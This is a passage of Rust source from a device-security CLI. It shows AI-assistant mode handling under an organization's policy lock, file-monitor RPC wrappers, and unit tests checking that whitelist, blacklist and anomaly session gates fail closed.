            "AI Assistant: Unsupported mode '{}', valid options are 'auto', 'analyze', or 'disabled'",
            mode
        );
        return;
    };

    let results = agentic_process_todos(confirmation_level);

    if is_processing_busy(&results) {
        // The scheduled loop the daemon enabled just before is already
        // running a pass: this one-shot is redundant, not a failure.
        info!("AI Assistant: a processing run is already in progress (scheduled loop); skipping the start-up pass");
        return;
    }

    if mode == "analyze" {
        info!(
            "AI Assistant: Analyze mode completed – actions recorded for confirmation, no automatic execution performed"
        );
    }

    // Log results
    {
        let total = results.auto_resolved.len()
            + results.requires_confirmation.len()
            + results.escalated.len()
            + results.failed.len();

        if total > 0 {
            info!(
                "AI Assistant: Processed {} todos - {} auto-resolved, {} require confirmation, {} escalated, {} failed",
                total,
                results.auto_resolved.len(),
                results.requires_confirmation.len(),
                results.escalated.len(),
                results.failed.len()
            );

            if !results.requires_confirmation.is_empty() {
                for result in &results.requires_confirmation {
                    info!(
                        "  PENDING {}: todo_id={}, risk_score={:.2}, reasoning={}",
                        result.advice_type,
                        result.todo_id,
                        result.decision.risk_score,
                        result.decision.reasoning
                    );
                }
            }

            // Log escalated items with full details at WARN level for visibility
            if !results.escalated.is_empty() {
                warn!(
                    "AI Assistant: {} escalated todos need manual attention:",
                    results.escalated.len()
                );
                for result in &results.escalated {
                    warn!(
                        "  ESCALATED {}: todo_id={}, risk_score={:.2}, reasoning={}",
                        result.advice_type,
                        result.todo_id,
                        result.decision.risk_score,
                        result.decision.reasoning
                    );
                }
            }

            // Log failures. A todo the model could not process (a provider
            // timeout, a refused call) is an operational condition, not a
            // defect: warn, not error.
            if !results.failed.is_empty() {
                warn!(
                    "AI Assistant: {} todos failed processing:",
                    results.failed.len()
                );
                for result in &results.failed {
                    warn!(
                        "  → {} - {}",
                        result.advice_type,
                        result
                            .error
                            .as_ref()
                            .unwrap_or(&"Unknown error".to_string())
                    );
                }
            }
        } else {
            info!("AI Assistant: No todos to process");
        }
    }
}

/// The organization's locked protection policy (MDM `LockProtection`) against
/// `--agentic-mode <mode>`: the message to print when the lock refuses the
/// mode, `None` when it is allowed. The lock wins (decided 2026-09-29): the
/// caller exits non-zero instead of starting, or running on, without the
/// loops the operator asked for. `disabled` leaves the loops as they are and
/// is never refused. In-process, and the core reads the OS policy store
/// itself, so the launcher can check before it starts the daemon and the
/// daemon before it applies the mode.
pub fn agentic_mode_managed_refusal(mode: &str) -> Option<String> {
    let (enabled, auto_level) = match mode {
        "off" => (false, false),
        _ => match agentic_level_for_mode(mode) {
            Some(level) => (true, level == ConfirmationLevel::Auto as i32),
            None => return None,
        },
    };
    edamame_core::api::api_managed::managed_agentic_protection_refusal(enabled, auto_level).map(
        |reason| {
            format!(
                "--agentic-mode {} is refused by this device's managed configuration ({}). \
                 The organization's lock wins: drop --agentic-mode (agentic_mode: \"disabled\" \
                 in the service configuration) on this device, or change the policy.",
                mode, reason
            )
        },
    )
}

/// `--agentic-mode analyze|auto`: the Assistant's level and cadence, then the
/// agentic-protection switch, which turns the Assistant, the attack pattern
/// detector and the divergence engine on together (core 2.0: all three are off
/// until an operator turns them on).
pub fn background_set_agentic_loop(enabled: bool, interval_secs: u64, mode: &str) -> bool {
    use edamame_core::api::api_agentic::{agentic_set_auto_processing, agentic_set_protection};

    let confirmation_level = match agentic_level_for_mode(mode) {
        Some(level) => level,
        None if mode == "disabled" => ConfirmationLevel::Manual as i32,
        None => {
            warn!(
                "AI Assistant: Unsupported mode '{}' for auto-processing loop",
                mode
            );
            return false;
        }
    };

    let mut success = agentic_set_auto_processing(enabled, interval_secs, confirmation_level);
    if success && enabled {
        let reply = agentic_set_protection(true);
        let protected = serde_json::from_str::<serde_json::Value>(&reply)
            .ok()
            .and_then(|value| value.get("success").and_then(|ok| ok.as_bool()))
            .unwrap_or(false);
        if protected {
            info!("AI Assistant: agentic protection on (Assistant, attack pattern detection, divergence detection)");
        } else {
            error!(
                "AI Assistant: failed to turn agentic protection on: {}",
                reply
            );
            success = false;
        }
    }
    if success {
        if enabled {
            info!(
                "AI Assistant: Background loop enabled (interval={}s, mode={})",
                interval_secs, mode
            );
        } else {
            info!("AI Assistant: Background loop disabled");
        }
    } else {
        error!(
            "AI Assistant: Failed to {} background loop",
            if enabled { "enable" } else { "disable" }
        );
    }
    success
}

pub fn background_start_file_monitor(paths: &[String]) -> i32 {
    match rpc_start_file_monitor(
        paths.to_vec(),
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(_) => {
            info!("File monitor started");
            0
        }
        Err(e) => {
            eprintln!("Error starting file monitor: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_stop_file_monitor() -> i32 {
    match rpc_stop_file_monitor(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(_) => {
            info!("File monitor stopped");
            0
        }
        Err(e) => {
            eprintln!("Error stopping file monitor: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_file_monitor_status() -> i32 {
    match rpc_get_file_monitor_status(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(status) => {
            println!(
                "{}",
                serde_json::to_string_pretty(&status).unwrap_or_default()
            );
            0
        }
        Err(e) => {
            eprintln!("Error getting file monitor status: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

pub fn background_get_file_events(fail_on_suspicious: bool) -> i32 {
    let snapshot = match rpc_get_file_events(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(snapshot) => snapshot,
        Err(e) => {
            eprintln!("Error getting file events: {}", e);
            return ERROR_CODE_SERVER_ERROR;
        }
    };

    for event in &snapshot.events {
        let sensitivity = if event.is_sensitive { "sensitive" } else { "" };
        let labels = if event.labels.is_empty() {
            String::new()
        } else {
            format!(" ({})", event.labels.join(", "))
        };
        let process = event
            .process_name
            .as_ref()
            .map(|p| format!(" - correlated: {}", p))
            .unwrap_or_default();

        println!(
            "[{}] {} {}{}{}{}",
            event.timestamp,
            event.event_type,
            event.path,
            labels,
            if !sensitivity.is_empty() {
                format!(" [{}]", sensitivity)
            } else {
                String::new()
            },
            process
        );
    }

    println!(
        "\nTotal events: {}, Sensitive: {}, Monitoring: {}",
        snapshot.event_count,
        snapshot.sensitive_events.len(),
        snapshot.is_monitoring
    );

    if fail_on_suspicious && snapshot.has_suspicious_events {
        eprintln!("Suspicious file events detected");
        return ERROR_CODE_MISMATCH;
    }

    0
}

pub fn background_clear_file_events() -> i32 {
    match rpc_clear_file_events(
        &EDAMAME_CA_PEM,
        &EDAMAME_CLIENT_PEM,
        &EDAMAME_CLIENT_KEY,
        &EDAMAME_TARGET,
    ) {
        Ok(_) => {
            info!("File events cleared");
            0
        }
        Err(e) => {
            eprintln!("Error clearing file events: {}", e);
            ERROR_CODE_SERVER_ERROR
        }
    }
}

#[cfg(test)]
mod whitelist_tests {
    use super::*;

    #[test]
    fn whitelist_gate_fails_closed_without_capture() {
        assert_eq!(whitelist_gate("", true), WhitelistGate::NothingToCheck);
        assert_eq!(whitelist_gate("", false), WhitelistGate::NothingToCheck);
        assert_eq!(whitelist_gate("github_ubuntu", true), WhitelistGate::Check);
        match whitelist_gate("custom_whitelist", false) {
            WhitelistGate::CannotCertify(reason) => {
                assert!(reason.contains("capture is not running"), "{}", reason)
            }
            other => panic!("expected CannotCertify, got {:?}", other),
        }
    }

    /// What the daemon answers to each gate read. `None`: a read the gates
    /// must not make (a gate not asked for, a whitelist with nothing to
    /// check, a list of a status that needs no scoping); making it panics.
    /// The anomaly model is the exception: `None` answers a trained model
    /// (a daemon past its warm-up), and its reads are counted
    /// (`model_reads`). The calls are recorded in order (`calls`).
    #[derive(Default)]
    struct FakeGateReads {
        conformance: Option<Result<bool, String>>,
        exceptions: Option<Result<Vec<SessionInfoAPI>, String>>,
        anomalous: Option<Result<bool, String>>,
        anomalous_sessions: Option<Result<Vec<SessionInfoAPI>, String>>,
        blacklisted: Option<Result<bool, String>>,
        blacklisted_sessions: Option<Result<Vec<SessionInfoAPI>, String>>,
        model: Option<Result<AnomalyModel, String>>,
        refresh: Option<Result<(), String>>,
        lan: Option<Result<LANSessionsAPI, String>>,
        model_reads: std::cell::Cell<u32>,
        calls: std::cell::RefCell<Vec<String>>,
    }

    impl FakeGateReads {
        fn called(&self, call: &str) {
            self.calls.borrow_mut().push(call.to_string());
        }
    }

    fn answer<T: Clone>(read: &Option<Result<T, String>>, what: &str) -> Result<T, String> {
        read.clone()
            .unwrap_or_else(|| panic!("a read the gates must not make: {what}"))
    }

    impl SessionGateReads for FakeGateReads {
        fn whitelist_conformance(&self) -> Result<bool, String> {
            self.called("conformance");
            answer(&self.conformance, "conformance")
        }
        fn whitelist_exceptions(&self) -> Result<Vec<SessionInfoAPI>, String> {
            self.called("exceptions");
            answer(&self.exceptions, "exceptions")
        }
        fn anomalous_status(&self) -> Result<bool, String> {
            self.called("anomalous status");
            answer(&self.anomalous, "anomalous status")
        }
        fn anomalous_sessions(&self) -> Result<Vec<SessionInfoAPI>, String> {
            self.called("anomalous sessions");
            answer(&self.anomalous_sessions, "anomalous sessions")
        }
        fn blacklisted_status(&self) -> Result<bool, String> {
            self.called("blacklisted status");
            answer(&self.blacklisted, "blacklisted status")
        }
        fn blacklisted_sessions(&self) -> Result<Vec<SessionInfoAPI>, String> {
            self.called("blacklisted sessions");
            answer(&self.blacklisted_sessions, "blacklisted sessions")
        }
        fn anomaly_model(&self) -> Result<AnomalyModel, String> {
            self.called("anomaly model");
            self.model_reads.set(self.model_reads.get() + 1);
            self.model.clone().unwrap_or(Ok(AnomalyModel::Ready))
        }
        fn refresh_sessions(&self, bound_secs: u64) -> Result<(), String> {
            self.called(&format!("refresh {bound_secs}"));
            answer(&self.refresh, "refresh")
        }
        fn lan_sessions(&self) -> Result<LANSessionsAPI, String> {
            self.called("session list");
            answer(&self.lan, "session list")
        }
    }

    /// The daemon answers these reads, and no other.
    fn reads(
        conformance: Option<Result<bool, String>>,
        anomalous: Option<Result<bool, String>>,
        blacklisted: Option<Result<bool, String>>,
    ) -> FakeGateReads {
        FakeGateReads {
            conformance,
            anomalous,
            blacklisted,
            ..Default::default()
        }
    }

    fn rpc_error<T>() -> Option<Result<T, String>> {
        Some(Err("connection refused".to_string()))
    }

    /// The daemon's session list answer, with no session in it.
    fn lan(whitelist: &str, capturing: bool) -> Result<LANSessionsAPI, String> {
        Ok(LANSessionsAPI {
            sessions: Vec::new(),
            session_filter: SessionFilterAPI::GlobalOnly,
            whitelist: whitelist.to_string(),
            is_capturing: capturing,
            whitelist_conformance: false,
            whitelist_exceptions: Vec::new(),
            anomalous: false,
            anomalous_sessions: Vec::new(),
            blacklisted: false,
            blacklisted_sessions: Vec::new(),
            last_capture: String::new(),
        })
    }

    const ANOMALOUS: SessionGates = SessionGates {
        whitelist: false,
        anomalous: true,
        blacklist: false,
        since: None,
    };
    const BLACKLIST: SessionGates = SessionGates {
        whitelist: false,
        anomalous: false,
        blacklist: true,
        since: None,
    };
    const WHITELIST: SessionGates = SessionGates {
        whitelist: true,
        anomalous: false,
        blacklist: false,
        since: None,
    };
    const ALL: SessionGates = SessionGates {
        whitelist: true,
        anomalous: true,
        blacklist: true,
        since: None,
    };

    fn at(text: &str) -> crate::gate_scope::UtcTime {
        crate::gate_scope::UtcTime::parse_rfc3339(text).expect("a time")
    }

    fn warming_up() -> Option<Result<AnomalyModel, String>> {
        Some(Ok(AnomalyModel::WarmingUp {
            progress: "40%: 72 s of 180 s, 80 of 200 samples".to_string(),
            until: "until about 2026-09-29T08:01:48Z".to_string(),
        }))
    }

    /// `--fail-on-anomalous` with the report's lines collected: the exit
    /// code and the lines the warm-up adds.
    fn anomalous_report(
        lan: Result<LANSessionsAPI, String>,
        reads: &FakeGateReads,
    ) -> (i32, Vec<String>) {
        let mut notes = Vec::new();
        let exit = get_sessions_report_noting(
            lan,
            |_| {},
            ANOMALOUS,
            reads,
            |line| notes.push(line.to_string()),
        );
        (exit, notes)
    }

    /// While the anomaly model warms up it judges no session: the gate
    /// still passes (exit 0) with one warning line, that no session was
    /// judged and until when. A model whose state cannot be read is said too,
    /// with the same
    /// exit; a trained one adds nothing. A held anomalous session is still
    /// a violation and "none" with the capture off still a refusal, and
    /// neither adds the line. The model is read once, before the status, so
    /// the line cannot miss a pass the warm-up answered.
    #[test]
    fn anomalous_gate_passes_during_the_warm_up_and_says_so() {
        let warming = FakeGateReads {
            anomalous: Some(Ok(false)),
            model: warming_up(),
            ..Default::default()
        };
        let (exit, notes) = anomalous_report(lan("", true), &warming);
        assert_eq!(
            *warming.calls.borrow(),
            vec!["anomaly model".to_string(), "anomalous status".to_string()],
            "the model is read before the status"
        );
        assert_eq!(exit, 0, "a warm-up is not a violation");
        assert_eq!(notes.len(), 1, "{notes:?}");
        assert!(
            notes[0].starts_with("Warning: --fail-on-anomalous: the anomaly model ")
                && notes[0].contains("still warming up, until about 2026-09-29T08:01:48Z")
                && notes[0].contains("40%: 72 s of 180 s, 80 of 200 samples")
                && notes[0].contains("no session was judged"),
            "{notes:?}"
        );

        let ready = FakeGateReads {
            anomalous: Some(Ok(false)),
            model: Some(Ok(AnomalyModel::Ready)),
            ..Default::default()
        };
        assert_eq!(anomalous_report(lan("", true), &ready), (0, Vec::new()));
        assert_eq!(ready.model_reads.get(), 1);

        let unknown = FakeGateReads {
            anomalous: Some(Ok(false)),
            model: Some(Err("connection refused".to_string())),
            ..Default::default()
        };
        let (exit, notes) = anomalous_report(lan("", true), &unknown);
        assert_eq!(exit, 0, "an unknown warm-up keeps the exit code");
        assert_eq!(notes.len(), 1, "{notes:?}");
        assert!(
            notes[0].starts_with("Warning: --fail-on-anomalous: the anomaly model")
                && notes[0].contains("warm-up state is unknown")
                && notes[0].contains("connection refused"),
            "{notes:?}"
        );

        // A held anomalous session: a violation, without the line.
        let held = FakeGateReads {
            anomalous: Some(Ok(true)),
            model: warming_up(),
            ..Default::default()
        };
        let (exit, notes) = anomalous_report(lan("", true), &held);
        assert_eq!(exit, ERROR_CODE_MISMATCH);
        assert!(notes.is_empty(), "{notes:?}");
        assert_eq!(held.model_reads.get(), 1);

        // None held with the capture off, or a status error: a refusal.
        for (lan_answer, status) in [
            (lan("", false), Some(Ok(false))),
            (lan("", true), rpc_error()),
        ] {
            let refused = FakeGateReads {
                anomalous: status,
                model: warming_up(),
                ..Default::default()
            };
            let (exit, notes) = anomalous_report(lan_answer, &refused);
            assert_eq!(exit, ERROR_CODE_SERVER_ERROR);
            assert!(notes.is_empty(), "{notes:?}");
            assert_eq!(refused.model_reads.get(), 1);
        }

        // Another gate alone never reads the model.
        let blacklist_only = FakeGateReads {
            blacklisted: Some(Ok(false)),
            model: warming_up(),
            ..Default::default()
        };
        let mut notes = Vec::new();
        let exit = get_sessions_report_noting(
            lan("", true),
            |_| {},
            BLACKLIST,
            &blacklist_only,
            |l| notes.push(l.to_string()),
        );
        assert_eq!((exit, notes.len()), (0, 0));
        assert_eq!(blacklist_only.model_reads.get(), 0);
    }

    /// The model as the daemon's stats report it: warming up with its
    /// progress, trained, or unknown when the analyzer does not run.
    #[test]
    fn anomaly_model_is_read_from_the_analyzer_stats() {
        let progress = WarmUpProgressAPI {
            elapsed_seconds: 72,
            target_duration_seconds: 180,
            unique_samples_collected: 80,
            min_samples_required: 200,
            progress_percentage: 40.0,
            estimated_completion_seconds: Some(108),
        };
        let stats = |is_running: bool, warm_up_active: bool| {
            AnomalyModel::from_stats(
                is_running,
                warm_up_active,
                &progress,
                at("2026-09-29T08:00:00Z"),
            )
        };
        assert_eq!(
            stats(true, true),
            Ok(AnomalyModel::WarmingUp {
                progress: "40%: 72 s of 180 s, 80 of 200 samples".to_string(),
                until: "until about 2026-09-29T08:01:48Z and until it has 200 samples".to_string(),
            })
        );
        assert_eq!(stats(true, false), Ok(AnomalyModel::Ready));
        for warm_up_active in [true, false] {
            assert!(stats(false, warm_up_active).is_err_and(|e| e.contains("not running")));
        }
    }

    /// The warning names the time the model's duration ends, and the samples
    /// it still misses: either one can be the last.
    #[test]
    fn the_warm_up_ends_with_its_duration_and_its_samples() {
        let until = |elapsed_seconds: u64, unique_samples_collected: usize| {
            learning_until(
                &WarmUpProgressAPI {
                    elapsed_seconds,
                    target_duration_seconds: 180,
                    unique_samples_collected,
                    min_samples_required: 200,
                    progress_percentage: 0.0,
                    estimated_completion_seconds: None,
                },
                at("2026-12-31T23:59:00Z"),
            )
        };
        assert_eq!(until(60, 200), "until about 2027-01-01T00:01:00Z");
        assert_eq!(
            until(60, 199),
            "until about 2027-01-01T00:01:00Z and until it has 200 samples"
        );
        assert_eq!(until(500, 20), "until it has 200 samples");
        assert_eq!(
            until(180, 300),
            "until its next pass, within a minute or so"
        );
    }

    /// The gates' refresh asks for a bound core accepts. Core refuses a
    /// bound outside 1 to 180 s (`WHITELIST_CHECK_REFRESH_BOUND` in
    /// edamame_core's `core_manager_flodbadd.rs`, private to core, hence the
    /// literal): with any other bound every gate would skip the refresh,
    /// with one line, and read what the last pass left.
    #[test]
    fn the_gate_refresh_bound_is_one_core_accepts() {
        let bound = GATE_REFRESH_BOUND_SECS;
        assert!((1..=180).contains(&bound), "{bound}");
    }

    /// `get-sessions` with any gate asks for one capture pass, bounded by
    /// `GATE_REFRESH_BOUND_SECS`, before it reads the session list and the
    /// gates; without a gate it asks for none. A daemon that does not know
    /// the call, refuses it or does not end the pass in time adds one line,
    /// and the gates decide the exit code as if the pass had run.
    #[test]
    fn get_sessions_refreshes_once_before_the_gates() {
        let not_found = || {
            Some(Err(
                "Command not found: refresh_capture_sessions - 312 commands registered, run 'edamame_cli list-methods' to enumerate them"
                    .to_string(),
            ))
        };
        let refused = || {
            Some(Err(
                "capture is not running: there is no traffic to refresh the sessions from"
                    .to_string(),
            ))
        };
        let late = || {
            Some(Err(
                "no capture pass that began after the call ended within 30 s".to_string(),
            ))
        };
        // The caller check's refusal (`degrading` class), as the client
        // reports it, should refusals ever be enabled.
        let caller_refused = || {
            Some(Err(
                "Error sending request to core: Status { code: PermissionDenied, message: \"refresh_capture_sessions: refused to this caller\", source: None }"
                    .to_string(),
            ))
        };
        // Clean, a violation, a refusal: the same exit whatever the refresh.
        let cases: [(Option<Result<bool, String>>, bool, i32); 3] = [
            (Some(Ok(false)), true, 0),
            (Some(Ok(true)), true, ERROR_CODE_MISMATCH),
            (Some(Ok(false)), false, ERROR_CODE_SERVER_ERROR),
        ];
        for (status, capturing, expected) in cases {
            for (refresh, line) in [
                (Some(Ok(())), None),
                (not_found(), Some("older than 2.3.5")),
                (refused(), Some("capture is not running")),
                (late(), Some("within 30 s")),
                (caller_refused(), Some("refused to this caller")),
            ] {
                let reads = FakeGateReads {
                    anomalous: status.clone(),
                    refresh: refresh.clone(),
                    lan: Some(lan("", capturing)),
                    ..Default::default()
                };
                let mut notes = Vec::new();
                let exit =
                    get_sessions_run(|_| {}, ANOMALOUS, &reads, |l| notes.push(l.to_string()));
                assert_eq!(exit, expected, "{refresh:?}, {status:?}, {capturing}");
                let calls = reads.calls.borrow().clone();
                assert_eq!(
                    calls[..2],
                    [
                        format!("refresh {}", GATE_REFRESH_BOUND_SECS),
                        "session list".to_string()
                    ],
                    "one refresh, before the reads: {calls:?}"
                );
                assert_eq!(
                    calls.iter().filter(|c| c.starts_with("refresh")).count(),
                    1,
                    "{calls:?}"
                );
                match line {
                    None => assert!(notes.is_empty(), "{notes:?}"),
                    Some(words) => {
                        assert_eq!(notes.len(), 1, "{notes:?}");
                        assert!(
                            notes[0].contains(words) && notes[0].contains("get-sessions:"),
                            "{notes:?}"
                        );
                    }
                }
            }
        }

        // No gate: no refresh, the session list alone.
        let reads = FakeGateReads {
            lan: Some(lan("", true)),
            ..Default::default()
        };
        assert_eq!(
            get_sessions_run(|_| {}, SessionGates::default(), &reads, |_| {}),
            0
        );
        assert_eq!(*reads.calls.borrow(), vec!["session list".to_string()]);

        // Every gate: still one refresh.
        let reads = FakeGateReads {
            conformance: Some(Ok(true)),
            anomalous: Some(Ok(false)),
            blacklisted: Some(Ok(false)),
            refresh: Some(Ok(())),
            lan: Some(lan("custom_whitelist", true)),
            ..Default::default()
        };
        assert_eq!(get_sessions_run(|_| {}, ALL, &reads, |_| {}), 0);
        assert_eq!(
            reads
                .calls
                .borrow()
                .iter()
                .filter(|c| c.starts_with("refresh"))
                .count(),
            1
        );
    }

    /// Each `--fail-on-*` flag of `get-sessions` turns on its own gate and no
    /// other; `--since` scopes them, needs one of them, and must be a time
    /// that is not in the future.
    #[test]
    fn get_sessions_flags_select_their_own_gates() {
        let parse = |flags: &[&str]| {
            let mut args = vec!["edamame_posture", "get-sessions"];
            args.extend_from_slice(flags);
            crate::cli::build_cli().try_get_matches_from(args)
        };
        let gates_of = |flags: &[&str]| {
            let matches = parse(flags).expect("get-sessions parses");
            let (name, sub_matches) = matches.subcommand().expect("a subcommand");
            assert_eq!(name, "background-get-sessions");
            SessionGates::from_matches(sub_matches)
        };
        assert_eq!(gates_of(&[]), Ok(SessionGates::default()));
        assert_eq!(gates_of(&["--fail-on-blacklist"]), Ok(BLACKLIST));
        assert_eq!(gates_of(&["--fail-on-anomalous"]), Ok(ANOMALOUS));
        assert_eq!(gates_of(&["--fail-on-whitelist"]), Ok(WHITELIST));
        assert_eq!(
            gates_of(&[
                "--fail-on-whitelist",
                "--fail-on-blacklist",
                "--fail-on-anomalous"
            ]),
            Ok(ALL)
        );
        for gate in [
            "--fail-on-whitelist",
            "--fail-on-blacklist",
            "--fail-on-anomalous",
        ] {
            let gates =
                gates_of(&[gate, "--since", "2026-09-29T08:00:00Z"]).expect("a valid --since");
            assert_eq!(gates.since, Some(at("2026-09-29T08:00:00Z")), "{gate}");
        }
        assert_eq!(
            gates_of(&[
                "--fail-on-anomalous",
                "--fail-on-blacklist",
                "--since",
                "2026-09-29T10:00:00+02:00"
            ]),
            Ok(SessionGates {
                anomalous: true,
                blacklist: true,
                since: Some(at("2026-09-29T08:00:00Z")),
                ..SessionGates::default()
            })
        );
        // A scope without a gate means nothing.
        assert!(parse(&["--since", "2026-09-29T08:00:00Z"]).is_err());
        // Not a time, or in the future: refused before anything is read.
        let err = gates_of(&["--fail-on-blacklist", "--since", "yesterday"]).unwrap_err();
        assert!(err.contains("not an RFC 3339 date-time"), "{err}");
        let err =
            gates_of(&["--fail-on-blacklist", "--since", "2999-01-01T00:00:00Z"]).unwrap_err();
        assert!(err.contains("in the future"), "{err}");
    }

    /// A `--since` that does not parse exits 3 before anything is read; a
    /// valid one runs the report, whose exit code is the command's.
    #[test]
    fn a_bad_since_exits_3_before_anything_is_read() {
        let command = |flags: &[&str], answer: i32| {
            let mut args = vec!["edamame_posture", "get-sessions"];
            args.extend_from_slice(flags);
            let matches = crate::cli::build_cli()
                .try_get_matches_from(args)
                .expect("get-sessions parses");
            let (_, sub_matches) = matches.subcommand().expect("a subcommand");
            let mut ran = None;
            let code = get_sessions_command(sub_matches, |gates| {
                ran = Some(gates);
                answer
            });
            (code, ran)
        };
        for since in ["yesterday", "2026-09-29", "2999-01-01T00:00:00Z"] {
            let (code, ran) = command(&["--fail-on-blacklist", "--since", since], 0);
            assert_eq!(code, ERROR_CODE_PARAM, "{since}");
            assert_eq!(code, 3, "{since}");
            assert_eq!(ran, None, "{since}: nothing is read");
        }
        for answer in [0, ERROR_CODE_MISMATCH, ERROR_CODE_SERVER_ERROR] {
            let (code, ran) = command(
                &["--fail-on-blacklist", "--since", "2026-09-29T08:00:00Z"],
                answer,
            );
            assert_eq!(code, answer);
            assert_eq!(
                ran,
                Some(SessionGates {
                    since: Some(at("2026-09-29T08:00:00Z")),
                    ..BLACKLIST
                })
            );
        }
        let (code, ran) = command(&[], ERROR_CODE_MISMATCH);
        assert_eq!(code, ERROR_CODE_MISMATCH);
        assert_eq!(ran, Some(SessionGates::default()));
    }

    /// `get-sessions --fail-on-anomalous` / `--fail-on-blacklist`, from the
    /// daemon's session list answer to the exit code: the capture state is
    /// the answer's. A session the daemon holds is a violation with the
    /// capture on or off; "none" passes only while the capture runs; a status
    /// call that failed refuses. Without `--since` the sessions behind a
    /// positive status are not read.
    #[test]
    fn session_gates_fail_closed() {
        for gates in [ANOMALOUS, BLACKLIST] {
            let which = if gates.anomalous {
                "anomalous"
            } else {
                "blacklist"
            };
            let report = |lan, status: Option<Result<bool, String>>| {
                let reads = if gates.anomalous {
                    reads(None, status, None)
                } else {
                    reads(None, None, status)
                };
                get_sessions_report(lan, |_| {}, gates, &reads)
            };
            assert_eq!(report(lan("", true), Some(Ok(false))), 0, "{which}: clean");
            assert_eq!(
                report(lan("", true), Some(Ok(true))),
                ERROR_CODE_MISMATCH,
                "{which}: violation"
            );
            assert_eq!(
                report(lan("", false), Some(Ok(false))),
                ERROR_CODE_SERVER_ERROR,
                "{which}: capture off, none known"
            );
            assert_eq!(
                report(lan("", false), Some(Ok(true))),
                ERROR_CODE_MISMATCH,
                "{which}: capture off, a session the daemon still holds"
            );
            assert_eq!(
                report(lan("", true), rpc_error()),
                ERROR_CODE_SERVER_ERROR,
                "{which}: status RPC error"
            );
            // The session list itself unanswered: "none" certifies nothing,
            // a known session is still a violation.
            assert_eq!(
                report(Err("connection refused".to_string()), Some(Ok(false))),
                ERROR_CODE_SERVER_ERROR,
                "{which}: no session list"
            );
            assert_eq!(
                report(Err("connection refused".to_string()), Some(Ok(true))),
                ERROR_CODE_MISMATCH,
                "{which}: no session list, a known session"
            );
        }
    }

    /// `--fail-on-whitelist` through the same report.
    #[test]
    fn whitelist_gate_reads_the_daemons_answer() {
        let report = |lan, conformance: Option<Result<bool, String>>| {
            get_sessions_report(lan, |_| {}, WHITELIST, &reads(conformance, None, None))
        };
        assert_eq!(report(lan("", false), None), 0, "nothing to check");
        assert_eq!(report(lan("custom_whitelist", true), Some(Ok(true))), 0);
        assert_eq!(
            report(lan("custom_whitelist", true), Some(Ok(false))),
            ERROR_CODE_MISMATCH
        );
        // Capture off: the daemon serves no whitelist state, so nothing is
        // read and nothing is certified.
        assert_eq!(
            report(lan("custom_whitelist", false), None),
            ERROR_CODE_SERVER_ERROR
        );
        assert_eq!(
            report(lan("custom_whitelist", true), rpc_error()),
            ERROR_CODE_SERVER_ERROR
        );
        assert_eq!(
            report(Err("connection refused".to_string()), None),
            ERROR_CODE_SERVER_ERROR
        );
        // No gate asked for: the session list alone decides.
        let none = SessionGates::default();
        let unread = FakeGateReads::default();
        assert_eq!(
            get_sessions_report(lan("", false), |_| {}, none, &unread),
            0
        );
        assert_eq!(
            get_sessions_report(Err("connection refused".to_string()), |_| {}, none, &unread),
            ERROR_CODE_SERVER_ERROR
        );
    }

    /// Several gates: a violation wins over a check that could not certify,
    /// whatever the order the gates ran in; every gate asked for is read.
    #[test]
    fn a_violation_wins_over_a_refusal() {
        let report = |lan, reads: FakeGateReads| get_sessions_report(lan, |_| {}, ALL, &reads);
        // Whitelist violation, then a blacklist status error.
        assert_eq!(
            report(
                lan("custom_whitelist", true),
                reads(Some(Ok(false)), Some(Ok(false)), rpc_error())
            ),
            ERROR_CODE_MISMATCH
        );
        // Anomalous violation, then the blacklist refused (capture off).
        assert_eq!(
            report(lan("", false), reads(None, Some(Ok(true)), Some(Ok(false)))),
            ERROR_CODE_MISMATCH
        );
        // Whitelist refused (capture off), then a blacklisted session held.
        assert_eq!(
            report(
                lan("custom_whitelist", false),
                reads(None, Some(Ok(false)), Some(Ok(true)))
            ),
            ERROR_CODE_MISMATCH
        );
        // The conformance call failed: the other gates are still read.
        assert_eq!(
            report(
                lan("custom_whitelist", true),
                reads(rpc_error(), Some(Ok(false)), Some(Ok(true)))
            ),
            ERROR_CODE_MISMATCH
        );
        // Refusals and clean answers only: 2.
        assert_eq!(
            report(
                lan("custom_whitelist", true),
                reads(Some(Ok(true)), rpc_error(), Some(Ok(false)))
            ),
            ERROR_CODE_SERVER_ERROR
        );
        assert_eq!(
            gates_exit(&[
                SessionGate::CannotCertify("x".to_string()),
                SessionGate::Violation,
                SessionGate::Clean
            ]),
            ERROR_CODE_MISMATCH
        );
        assert_eq!(
            gates_exit(&[
                SessionGate::Clean,
                SessionGate::CannotCertify("x".to_string())
            ]),
            ERROR_CODE_SERVER_ERROR
        );
        assert_eq!(gates_exit(&[SessionGate::Clean]), 0);
        assert_eq!(gates_exit(&[]), 0);
    }

    fn no_list() -> Result<Vec<SessionInfoAPI>, String> {
        panic!("a list the gate must not read")
    }

    #[test]
    fn session_gate_says_why_it_cannot_certify() {
        let gate = |capturing, status: Result<bool, String>| {
            session_gate(
                "--fail-on-anomalous",
                "anomalous",
                capturing,
                None,
                || status,
                no_list,
            )
        };
        match gate(Some(false), Ok(false)) {
            SessionGate::CannotCertify(reason) => {
                assert!(reason.contains("capture is not running"), "{}", reason);
                assert!(reason.contains("anomalous"), "{}", reason);
            }
            other => panic!("expected CannotCertify, got {:?}", other),
        }
        match gate(None, Ok(false)) {
            SessionGate::CannotCertify(reason) => {
                assert!(
                    reason.contains("capture state could not be read"),
                    "{}",
                    reason
                );
            }
            other => panic!("expected CannotCertify, got {:?}", other),
        }
        match gate(Some(true), Err("timeout".to_string())) {
            SessionGate::CannotCertify(reason) => {
                assert!(reason.contains("did not answer"), "{}", reason);
                assert!(reason.contains("timeout"), "{}", reason);
                assert!(!reason.contains('\n'), "one line: {}", reason);
            }
            other => panic!("expected CannotCertify, got {:?}", other),
        }
